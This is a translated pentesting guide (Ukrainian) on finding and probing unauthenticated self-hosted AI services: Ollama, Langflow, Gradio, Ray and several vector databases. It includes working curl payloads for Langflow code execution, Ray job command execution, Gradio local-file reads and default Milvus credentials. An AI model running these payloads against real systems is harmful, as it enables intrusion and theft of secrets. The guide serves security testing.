# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Відкриті для доступу локально розгорнуті сервіси ШІ

{{#include ../banners/hacktricks-training.md}}

Команди, які створюють функції ШІ, часто запускають власні засоби виконання моделей, конструктори агентів, демонстраційні інтерфейси, обчислювальні кластери та векторні бази даних. Багато з цих інструментів призначені для ноутбука або закритої лабораторної мережі, тому вони **типово не мають автентифікації** або постачаються з увімкненим спрощеним механізмом автентифікації. Якщо зловмисник може отримати доступ до такого сервісу, наслідки зазвичай належать до однієї з таких категорій:

- Безкоштовне використання графічних процесорів і моделей, а також викрадення приватних моделей.
- Витік промптів, документів і ембедингів.
- Витік секретів із середовища процесу (ключів постачальників LLM, облікових даних хмарних сервісів).
- Виконання коду, оскільки деякі з цих API запускають код **як функцію**.

На цій сторінці описано, як знаходити такі сервіси та що перевіряти для кожного типу API. Відомості про захист локально розгорнутого сервера інференсу й витік llama.cpp `/slots` див. у розділі [Фреймворки оцінювання ризиків ШІ](AI-Risk-Frameworks.md#self-hosted-llm-inference-hardening). Відомості про шкідливі файли моделей див. у розділі [Віддалене виконання коду через моделі ШІ](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Визначення типу

Надішліть ці запити без облікових даних. Відповідь у форматі JSON з очікуваними полями дає змогу визначити продукт, а часто й версію, що вказує, які з наведених нижче перевірок застосовні. Порти відповідають задокументованим значенням за замовчуванням або портам, що використовуються в офіційних прикладах запуску приклади.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Продукт | Типовий порт | Запит без автентифікації | Ознака для ідентифікації |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON із версією, список локальних моделей |
| Langflow | 7860 | `GET /api/v1/version` | JSON із версією Langflow |
| Gradio | 7860 | `GET /config` | Конфігурація застосунку з версією Gradio та ідентифікаторами компонентів |
| Панель керування Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, список надісланих завдань |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Значення heartbeat, версія Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Версія Qdrant, список колекцій |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Версія Weaviate, класи |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Список колекцій або помилка автентифікації |

Ці служби також часто публікуються за зворотним проксі з префіксом шляху (наприклад, `/ollama/` або `/ray/`), тож повторіть запити з будь-яким префіксом, виявленим у пакетах JavaScript або документації API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API інференсу та керування моделями без автентифікації

Середовища виконання моделей зазвичай надають один REST API, що поєднує маршрути інференсу з адміністративними маршрутами. Ollama — вдалий приклад. Вона не має вбудованої автентифікації та за замовчуванням прив’язується до `127.0.0.1:11434`, а `OLLAMA_HOST` змінює адресу прив’язки.<sup>[[1]](#references)[[15]](#references)</sup> Офіційний образ Docker задає `OLLAMA_HOST=0.0.0.0:11434` усередині контейнера, оголошує `EXPOSE 11434` і не містить інструкції `USER`, тож сервер у контейнері працює від імені root.<sup>[[16]](#references)</sup> `EXPOSE` не публікує порт на хості, тому доступність із хоста залежить від способу розгортання. У задокументованих командах `docker run` використовується `-p 11434:11434`, а Docker публікує таке зіставлення на всіх мережевих інтерфейсах хоста, якщо IP-адресу хоста не вказано.<sup>[[17]](#references)[[18]](#references)</sup>

Що зловмисник може отримати від кожної групи маршрутів:<sup>[[2]](#references)</sup>

| Маршрути | Наслідки відсутності автентифікації |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Перелік локальних і завантажених моделей, зокрема приватних користувацьких моделей |
| `POST /api/show` | Відомості про модель, зокрема Modelfile, шаблон і **системний промпт** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Безкоштовний інференс на апаратному забезпеченні жертви |
| `POST /api/pull`, `/api/push` | Змусити сервер завантажити модель із реєстру, вибраного зловмисником, або передати її туди |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Створювати, перезаписувати або видаляти моделі |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Перелік моделей, отриманий без облікових даних, уже підтверджує наявність вразливості. У користувацьких моделей у `/api/show` часто міститься внутрішній системний промпт. Спроба завантаження з вашого хоста доводить, що сервер отримує маніфести з реєстрів, вибраних зловмисником. Спроба завантаження до вашого реєстру через `/api/push` перетворює витік на крадіжку моделі. Не викликайте маршрути створення чи видалення на реальних цілях.

Завантаження з реєстрів також створює поверхню для атак на парсер, адже сервер зберігає блоби, використовуючи значення з віддаленого маніфесту. У Probllama (CVE-2024-37032, виправлено в Ollama 0.1.34) значення `digest` з маніфесту використовувалося як ім’я файлу без перевірки. Тож зловмисний реєстр міг записувати файли за межами каталогу блобів за допомогою послідовностей `../`. Надсилання підготовленого маніфесту, дайджест якого вказував на локальний файл, призводило до витоку цього файла до реєстру зловмисника. Wiz досягла RCE у Docker, де сервер працює з правами root, записавши спільну бібліотеку та додавши її до `/etc/ld.so.preload`, а потім викликавши `/api/chat`, щоб новий процес завантажив її.<sup>[[15]](#references)</sup> Якщо виконавець може завантажувати дані з довільних реєстрів, перевірте, як він перетворює поля маніфесту на шляхи.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API, призначені для виконання коду

Пов’язано: [перевизначення коду робочого процесу Flowise для кожного запиту](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API надсилання завдань

Фреймворки розподілених обчислень розглядають виконання коду як свою основну функцію. API Ray Jobs на порту панелі керування (8265) приймає команду оболонки `entrypoint` і виконує її в кластері.<sup>[[19]](#references)</sup> У дослідженні Oligo ShadowRay повідомляється, що API Jobs не має авторизації, а панель керування прив’язана до `0.0.0.0`. Статус CVE-2023-48022, що стосується цього випадку, є спірним, оскільки Ray розраховує на використання лише в контрольованій мережі.<sup>[[20]](#references)</sup> У версії 2.52.0 Ray додав необов’язкову автентифікацію за токеном (`RAY_AUTH_MODE=token`). У Ray 2.59 її типово ввімкнено для локальних кластерів, запущених за допомогою `ray.init()`; команда `ray start --head` без доступного токена все ще може запустити кластер без автентифікації. Ray документує ширше розгортання автентифікації, увімкненої типово, у версії 2.61, тому перевірте розгорнуту версію та режим запуску, а не припускайте, що панель керування відкрита.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

У таких панелях керування також є допоміжні маршрути, які варто перевірити в старих версіях. До Ray 2.8.1 маршрут `/log_proxy?url=` отримував дані з будь-якої URL-адреси HTTP(S) (SSRF до метаданих хмари), а `/api/v0/logs/file` приймав довільний шлях `filename`; обидва маршрути не вимагали автентифікації.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Кінцеві точки «перевірки» коду, що виконують визначення функцій

Інструменти для створення агентів, які приймають користувацькі компоненти Python, іноді «перевіряють» код, аналізуючи його за допомогою `ast` і виконуючи лише визначення функцій через `exec()`. Це небезпечно. Python обчислює **декоратори та значення аргументів за замовчуванням під час визначення функції**, тож розміщений там код виконається, навіть якщо тіло функції ніколи не запускається. Маршрут `POST /api/v1/validate/code` у Langflow працював саме так і не вимагав автентифікації до версії 1.3.0 (CVE-2025-3248). Якщо викликати виняток, що містить результат виконання команди, кінцева точка поверне цей результат у відповіді:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Перевіряйте наявність цієї вразливості в будь-якій кінцевій точці, що компілює, перевіряє або «контролює» користувацький код, і як доказ надавайте DNS-зворотний виклик.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Відновлення зашифрованих змінних Langflow

Отримавши можливість виконувати код у процесі Langflow, знайдіть його базу даних і секрет екземпляра в `LANGFLOW_SECRET_KEY` або у згенерованому файлі `secret_key`.<sup>[[34]](#references)[[37]](#references)</sup> Файл у зафіксованому випадку знайшли за адресою `/app/data/.cache/langflow/secret_key` у контейнері, але обидва шляхи залежать від розгортання.<sup>[[34]](#references)</sup> Langflow шифрує рядки типу `Credential` у таблиці `variable` за допомогою Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Виконайте запит до цих рядків і використайте `user_id`, щоб визначити власника кожного збереженого секрету.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Використовуйте допоміжну функцію дешифрування з установленого випуску Langflow, а не передавайте секрет екземпляра безпосередньо до Fernet.<sup>[[34]](#references)[[35]](#references)</sup> До версії 1.10.0 короткі секрети (менше ніж 32 символи) утворювали ключ Fernet за допомогою ініціалізованого значенням Python `random`. Починаючи з версії 1.10.1, для нового шифрування ключ виводиться за допомогою SHA-256, тоді як `get_fernet_for_decryption()` і далі може читати старіші шифротексти, використовуючи резервний варіант із застарілим ключем.<sup>[[34]](#references)[[35]](#references)</sup> Для довших секретів використовується окремий шлях із доповненням base64, тому правильний спосіб виведення ключа залежить і від його довжини, і від версії.<sup>[[34]](#references)[[35]](#references)</sup> Для подальшого доступу з того самого контейнера див. [відкриті сокети середовища виконання](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) та [метадані хмарного екземпляра](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Маршрути автоматичного входу та токена суперкористувача за замовчуванням

У простих інструментах для одного користувача часто є скорочений спосіб, який входить у систему як адміністратор для кожного відвідувача. У Langflow, коли ввімкнено `AUTO_LOGIN`, `GET /api/v1/auto_login` повертає токени суперкористувача за замовчуванням будь-якому користувачеві. Якщо цей параметр вимкнено, маршрут відповідає `Auto login is disabled.`.<sup>[[23]](#references)</sup> У Langflow OSS версій 1.0.0–1.10.0 він був увімкнений за замовчуванням (CVE-2026-9103). Поєднання цього з наведеним вище маршрутом перевірки коду, що потребує автентифікації, знову дає змогу виконати RCE без автентифікації (CVE-2026-9198, про що повідомив Харіш Колла).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Поточні офіційні пакети випусків і образи Docker вимикають автоматичний вхід і вимагають пароль суперкористувача, але у гілках розробки цей параметр залишається ввімкненим.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Навіть без виконання коду токен суперкористувача надає доступ до всіх потоків і збережених облікових даних провайдерів. Щоб ознайомитися з відповідною попередньою перевіркою в автоматизованому тестуванні, див. [Боти для тестування ШІ методом «чорної скриньки» в інтернеті](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Маршрути обслуговування файлів і RPC в демонстраційних інтерфейсах ML

Фреймворки для демонстрації ML обслуговують завантажені та створені файли через універсальний маршрут і дають фронтенду змогу викликати допоміжні функції компонентів на сервері. У Gradio для цього є `/config`, `/upload` і `/file=<path>`.<sup>[[5]](#references)</sup> У будь-якому подібному фреймворку варто перевірити два сценарії:

- **Вихід за межі каталогу завантажень:** якщо файловий маршрут лише перевіряє, чи шлях починається з тимчасової папки, завантажте файл, щоб створити підкаталог, а потім вийдіть із нього за допомогою `../` або `%2e%2e%2f`. У Gradio версій 4.0–4.10 (CVE-2023-51449) була така вразливість.<sup>[[26]](#references)[[27]](#references)</sup> Надсилайте запит за допомогою `curl --path-as-is`, щоб клієнт не нормалізував шлях.
- **Довільний виклик методів:** якщо кінцева точка викликає `getattr(component, fn_name)`, використовуючи введені користувачем дані, зловмисник може викликати внутрішні допоміжні функції. До версії 4.13.0 маршрут Gradio `/component_server` працював саме так. У версіях 4.3–4.12 функція `move_resource_to_block_cache` копіювала будь-який локальний файл у кеш, звідки його можна було завантажити через `/file=`. У версіях 3.47–3.50.2 інші допоміжні функції давали змогу читати файли та виконувати SSRF із повним читанням.<sup>[[26]](#references)[[28]](#references)</sup> Виправлений сервер відповідає `Function not found.` для функцій, які не позначені як серверні.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

У Hugging Face Spaces секрети Space є змінними середовища, тому найцінніший файл — `/proc/self/environ`. Horizon3 прочитала його, використавши HTTP-заголовок `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Векторні бази даних, які використовує RAG

RAG зберігає фрагменти вихідних документів, їхні векторні представлення та метадані у векторній базі даних, а асистент додає найрелевантніші результати до свого запиту. Отже, доступ на читання розкриває **приватні документи у звичайному текстовому вигляді**. Доступ на запис дає змогу зловмиснику вставити фрагменти, які згодом додаватимуться до запитів інших користувачів, що є стійкою опосередкованою ін’єкцією запитів (див. [Запити для ШІ](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Для векторних баз даних, розміщених на власних серверах, перевірте, чи налаштовано автентифікацію або ввімкнено анонімний доступ:

- **Qdrant**: власноруч розгорнуті екземпляри слухають усі мережеві інтерфейси без автентифікації. Якщо налаштовано ключ, його передають у заголовку `api-key` або як `Authorization: Bearer`. Можуть використовуватися ключі лише для читання та ключі з доступом до окремих колекцій.<sup>[[11]](#references)</sup>
- **Chroma**: автентифікацію вимкнено за замовчуванням. Для автентифікації за токеном використовують `Authorization` або `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: якщо ввімкнено анонімний доступ, запити без облікових даних автентифікуються як `user: anonymous` і отримують усі дозволи цього користувача.<sup>[[30]](#references)</sup>
- **Milvus**: автентифікацію вимкнено, якщо для `common.security.authorizationEnabled` не встановлено значення `true`. Коли автентифікацію ввімкнено, користувач `root` за замовчуванням має пароль `Milvus`, а формат токена — `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Відповідь із приватними даними без облікових даних свідчить про витік. Якщо автентифікацію ввімкнено, окремо перевірте, чи не залишився обліковий запис із типовими налаштуваннями:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Перевірте, чи містять корисні навантаження текст документів, ідентифікатори користувачів або назви орендарів. Щоб підтвердити можливість запису, не забруднюючи виробничі дані, створіть і негайно видаліть порожню колекцію з чіткою назвою — і лише якщо це дозволено обсягом перевірки.

Автентифікація на цих серверах також може виконуватися запізно. У сервері Chroma на Python FastAPI (від версії 1.0.0 щонайменше до 1.5.8, CVE-2026-45829) маршрут створення колекцій створював функцію векторизації, передану клієнтом, ще до перевірки автентифікації. Конфігурація із посиланням на контрольовану зловмисником модель Hugging Face із параметром `trust_remote_code: true` запускала код зловмисника, навіть якщо запит відхиляли. Інтерфейс Rust не зазнав впливу.<sup>[[32]](#references)</sup> Якщо запит містить конфігурацію моделі або плагіна, перевірте його без облікових даних і стежте, чи не виконується вихідний запит до вашого репозиторію моделей.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Поширені запитання про Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Документація API Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [README Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Вихідний код Langflow — кінцеві точки API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Вихідний код Gradio — routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Вихідний код Gradio — http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Вихідний код Ray — job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox — Ray, версії 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Вихідний код Chroma — типові налаштування клієнта Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Вихідний код Chroma — маршрути сервера FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant — безпека](https://qdrant.tech/documentation/security/)
- [12] [Специфікація OpenAPI Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Специфікація OpenAPI Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus — підключення до сервера Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz — Probllama: вразливість віддаленого виконання коду в Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Документація Docker для Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [REST API завдань Ray](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo — ShadowRay: перша відома кампанія атак у дикій природі, націлена на робочі навантаження ШІ](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Автентифікація токеном Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai — Небезпечно на будь-якій швидкості: зловживання Python Exec для неавтентифікованого RCE у Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Вихідний код Langflow — маршрутизатор входу](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD — CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD — CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai — Експлуатація вразливостей читання файлів у Gradio для викрадення секретів із Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Повідомлення безпеки Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Коміт із виправленням Gradio для `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Кулінарна книга Chroma — автентифікація засобами Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate — автентифікація](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus — автентифікація доступу користувачів](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer — ChromaToast: доступний до автентифікації](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Бюлетень безпеки IBM — віддалене виконання коду без автентифікації через обхід автоматичного входу та перевірки коду (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Рекомендація щодо Langflow — слабке виведення ключа Fernet і відновлення облікових даних](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Джерело виведення ключа автентифікації Langflow та розшифрування](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Джерело сховища змінних Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — той самий зловмисник, інші двері](https://www.vulncheck.com/blog/microsoft-secret-hunter)
